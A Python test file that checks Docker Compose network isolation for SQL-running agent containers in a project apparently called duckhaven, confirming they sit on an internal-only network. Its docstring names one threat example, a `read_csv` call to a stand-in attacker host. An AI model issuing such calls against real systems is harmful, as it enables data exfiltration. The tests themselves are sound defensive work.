"""Agent network wiring in the compose files.

An agent runs a broad SQL surface governed by the API's statement policy rather
than a hard allowlist, so it must be contained at the OS layer. Agents are
provisioned onto the isolated `duckhaven_internal` network **alone** — that is the
control that stops `read_csv('http://attacker/…')` reaching an arbitrary host. The
container hardening itself is set by the docker backend and pinned in
api/tests/unit/services/compute/test_docker_engine.py.

Scope note: this asserts the *manifest*. Whether Docker's `internal: true`
actually blocks egress cannot be checked from a pytest process outside the
compose network; that is verified by the documented runtime command in
docs/querying/sql-sessions.md. What CI can guarantee is that the wiring never
silently regresses.
"""

from pathlib import Path

import yaml

DEPLOY = Path(__file__).resolve().parents[2] / "deploy"

with (DEPLOY / "docker-compose.yml").open() as f:
    DEV = yaml.safe_load(f)
with (DEPLOY / "docker-compose.ha.yml").open() as f:
    HA = yaml.safe_load(f)

COMPOSE_FILES = (("dev", DEV), ("ha", HA))

# Everything an agent must be able to reach must share its isolated network.
AGENT_PEERS = {
    "dev": ("api", "polaris", "objectstore"),
    "ha": ("caddy", "polaris", "objectstore"),
}


def test_internal_network_declared_in_both_files():
    for name, compose in COMPOSE_FILES:
        networks = compose["networks"]
        assert "duckhaven_internal" in networks, name
        assert networks["duckhaven_internal"]["internal"] is True, name


def test_agents_are_provisioned_onto_the_internal_network():
    """The whole control: the docker backend attaches an agent to this one network."""
    assert DEV["services"]["api"]["environment"]["ELASTIC_DOCKER_NETWORK"] == "duckhaven_internal"
    assert HA["x-api-base"]["environment"]["ELASTIC_DOCKER_NETWORK"] == "duckhaven_internal"


def test_agent_peers_join_the_internal_network():
    for name, compose in COMPOSE_FILES:
        for peer in AGENT_PEERS[name]:
            networks = compose["services"][peer]["networks"]
            assert "duckhaven_internal" in networks, f"{name}:{peer}"
            # They keep their own outbound access (OIDC, external object stores).
            assert "default" in networks, f"{name}:{peer}"


def test_both_api_replicas_join_the_internal_network():
    for replica in ("api-1", "api-2"):
        assert "duckhaven_internal" in HA["services"][replica]["networks"], replica


def test_egress_opt_out_override_only_lifts_the_internal_flag():
    """Agents are not compose services, so the opt-out cannot add a network to
    them: it makes the one network they join an ordinary bridge, and nothing else."""
    path = DEPLOY / "docker-compose.egress-opt-out.yml"
    assert path.is_file()
    with path.open() as f:
        override = yaml.safe_load(f)
    assert set(override) == {"networks"}
    assert override["networks"] == {"duckhaven_internal": {"internal": False}}
